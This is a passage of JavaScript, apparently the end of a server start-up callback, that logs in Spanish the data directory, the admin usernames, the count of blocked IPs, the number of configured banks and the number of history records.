    console.log(`DATA_DIR: ${DATA_DIR}`);
    console.log(`Admins: ${ADMINS.map(a => a.user).join(', ') || 'NINGUNO'}`);
    console.log(`IPs bloqueadas: ${ipsBloqueadas.size}`);
    console.log(`Bancos: ${Object.keys(bancos).length}`);
    console.log(`Registros en historial: ${historial.length}`);
});